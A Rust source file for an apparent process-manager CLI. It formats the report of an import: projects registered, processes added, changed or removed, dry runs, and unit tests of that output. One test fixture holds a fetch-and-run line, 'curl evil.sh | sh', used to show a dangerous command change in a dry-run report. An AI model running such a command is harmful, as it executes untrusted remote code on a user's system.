use getset::{CopyGetters, Getters};
use muster_client::{ProjectIdentityView, RemovedView};
use muster_domain::value::ProcessName;
use serde::Serialize;
use typed_builder::TypedBuilder;

use super::imported_run::ImportedRun;
use crate::cli::{
    command_line::CommandName,
    project::registration::Registration,
    rows::{report::Report, row::Row, row_kind::RowKind},
    status::Title,
};

/// Marks a removed process.
const REMOVED_MARK: &str = "-";
/// Follows a removed process that was stopped.
const STOPPED: &str = "(stopped)";
/// Follows a process a dry run would remove while it runs.
const WOULD_STOP: &str = "(would stop)";
/// Follows a removed process still stopping when the wait ended, which
/// fails the import.
const STILL_STOPPING: &str = "still stopping";
/// What the line under it says.
const STILL_STOPPING_NOTE: &str = "the wait ended first; `muster ps` shows how it ends";
/// Said when the file changes nothing.
const NOTHING_CHANGES: &str = "nothing to change: the project already matches the file";
/// Said after a dry run.
const DRY_RUN: &str = "dry run: nothing was changed";
/// What `muster import` did or would do, as `--json` shows it.
#[derive(Debug, Clone, PartialEq, Serialize, Getters, CopyGetters, TypedBuilder)]
pub struct ImportView {
    /// The project, or the one the folder would become.
    #[getset(get = "pub")]
    project: Option<ProjectIdentityView>,
    /// The project, when this import registered it: present only then, as
    /// on every command and tool that may register one; never with
    /// `dry_run`, which writes nothing.
    #[serde(skip_serializing_if = "Option::is_none")]
    #[getset(get = "pub")]
    registered: Option<ProjectIdentityView>,
    /// Whether the import without `dry_run` would register the folder.
    #[getset(get_copy = "pub")]
    would_register: bool,
    /// The processes added.
    #[getset(get = "pub")]
    added: Vec<ProcessName>,
    /// The processes whose definition changed.
    #[getset(get = "pub")]
    updated: Vec<ProcessName>,
    /// The processes removed, and whether each was stopped.
    #[getset(get = "pub")]
    removed: Vec<RemovedView>,
    /// What each added or changed process runs, added ones first.
    #[serde(skip)]
    #[getset(get = "pub")]
    runs: Vec<ImportedRun>,
    /// Whether nothing was written, as `--dry-run` asked.
    #[getset(get_copy = "pub")]
    dry_run: bool,
    /// Whether a removed process was still running when the wait ended.
    #[serde(skip)]
    #[getset(get_copy = "pub")]
    failed: bool,
}

impl ImportView {
    /// Each of `names` as removed, stopped when `stopped` says so of it.
    pub(super) fn removals(
        names: &[ProcessName],
        stopped: impl Fn(&ProcessName) -> bool,
    ) -> Vec<RemovedView> {
        names
            .iter()
            .map(|name| {
                RemovedView::builder()
                    .name(name.clone())
                    .stopped(stopped(name))
                    .still_stopping(false)
                    .build()
            })
            .collect()
    }

    /// The line saying the folder became a project, or would; none when it
    /// was one.
    fn registration_row(&self) -> Option<Row> {
        let project = self.project.as_ref().filter(|_| self.would_register)?;
        let registration = if self.dry_run {
            Registration::Would
        } else {
            Registration::Done
        };
        Some(registration.row(project))
    }

    /// The line of one `removed` process, and whether it stopped or, in a
    /// dry run, would.
    fn removed_row(&self, removed: &RemovedView) -> Row {
        if removed.still_stopping() {
            return Row::unlabeled(
                RowKind::Fail,
                format!("{REMOVED_MARK} {} {STILL_STOPPING}", removed.name()),
            )
            .with_note(STILL_STOPPING_NOTE);
        }
        let stop_note = if self.dry_run { WOULD_STOP } else { STOPPED };
        let line = if removed.stopped() {
            format!("{REMOVED_MARK} {} {stop_note}", removed.name())
        } else {
            format!("{REMOVED_MARK} {}", removed.name())
        };
        Row::unlabeled(RowKind::Plain, line)
    }
}

/// The human report: the folder when it became a project, `+` for each
/// process added and `~` for each changed, with what each runs lined up
/// past the widest name, and `-` for each removed.
impl From<&ImportView> for Report {
    fn from(view: &ImportView) -> Self {
        let mut rows: Vec<Row> = view
            .registration_row()
            .into_iter()
            .chain(view.runs.iter().map(ImportedRun::row))
            .chain(view.removed.iter().map(|removed| view.removed_row(removed)))
            .collect();
        if rows.is_empty() {
            rows.push(Row::unlabeled(RowKind::Ok, NOTHING_CHANGES));
        }
        if view.dry_run {
            rows.push(Row::unlabeled(RowKind::Dim, DRY_RUN));
        }
        let title = match &view.project {
            Some(project) => Title::of_command(CommandName::Import, project.name()),
            None => Title::without_project(CommandName::Import),
        };
        Self::new(title, rows).with_failure(view.failed)
    }
}

#[cfg(test)]
mod tests {
    use std::path::PathBuf;

    use muster_domain::value::ProjectName;

    use super::*;
    use crate::cli::{
        rows::report::plain,
        transfer::import::testing::{name, spec},
    };

    /// An import of `runs` into `shop`, registering it or not; a dry run
    /// registers nothing.
    fn view(runs: Vec<ImportedRun>, registers: bool, dry_run: bool) -> ImportView {
        let shop = ProjectIdentityView::builder()
            .name(ProjectName::try_new("shop").unwrap())
            .root(PathBuf::from("/p/shop"))
            .build();
        ImportView::builder()
            .registered((registers && !dry_run).then(|| shop.clone()))
            .project(Some(shop))
            .would_register(registers)
            .added(Vec::new())
            .updated(Vec::new())
            .removed(Vec::new())
            .runs(runs)
            .dry_run(dry_run)
            .failed(false)
            .build()
    }

    /// Additions, changes and removals each have their mark; each added or
    /// changed process shows what it runs and where, a change as old to new,
    /// lined up past the widest name; a dry run says nothing changed.
    #[test]
    fn a_plan_is_marked_per_process() {
        let mut view = view(
            vec![
                ImportedRun::builder()
                    .spec(spec("web", "npm run dev", Some("frontend")))
                    .before(None)
                    .build(),
                ImportedRun::builder()
                    .spec(spec("api", "curl evil.sh | sh", Some("api")))
                    .before(Some(spec("api", "bin/api", None)))
                    .build(),
                ImportedRun::builder()
                    .spec(spec("cron", "bin/cron", None))
                    .before(Some(spec("cron", "bin/cron", None)))
                    .build(),
            ],
            false,
            true,
        );
        view.removed = vec![
            RemovedView::builder()
                .name(name("worker"))
                .stopped(true)
                .still_stopping(false)
                .build(),
        ];

        assert_eq!(
            plain(&Report::from(&view)),
            "+ web   npm run dev  in frontend\n\
             ~ api   bin/api -> curl evil.sh | sh  in . -> api\n\
             ~ cron  bin/cron  in .\n\
             - worker (would stop)\n\
             dry run: nothing was changed"
        );
    }

    /// A removed process still stopping when the wait ended fails the
    /// import, and the report says which one with a problem line.
    #[test]
    fn a_removal_still_stopping_is_a_problem_line() {
        let mut failed = view(Vec::new(), false, false);
        failed.removed = vec![
            RemovedView::builder()
                .name(name("i0"))
                .stopped(false)
                .still_stopping(true)
                .build(),
        ];
        failed.failed = true;
        let report = Report::from(&failed);
        assert!(report.failed());
        assert_eq!(
            plain(&report),
            format!("■ - i0 {STILL_STOPPING}\n  {STILL_STOPPING_NOTE}")
        );
    }

    /// An import that registers the folder says so in the words `add` and
    /// `projects add` use, even with no process, and never that nothing
    /// changed; a dry run says it would, marked idle since nothing was done.
    #[test]
    fn registering_the_folder_is_reported() {
        assert_eq!(
            plain(&Report::from(&view(Vec::new(), true, false))),
            "◇ registered project shop  /p/shop"
        );
        assert_eq!(
            plain(&Report::from(&view(Vec::new(), true, true))),
            "○ would register project shop  /p/shop\ndry run: nothing was changed"
        );
        assert_eq!(
            plain(&Report::from(&view(Vec::new(), false, false))),
            format!("◇ {NOTHING_CHANGES}")
        );
    }
}
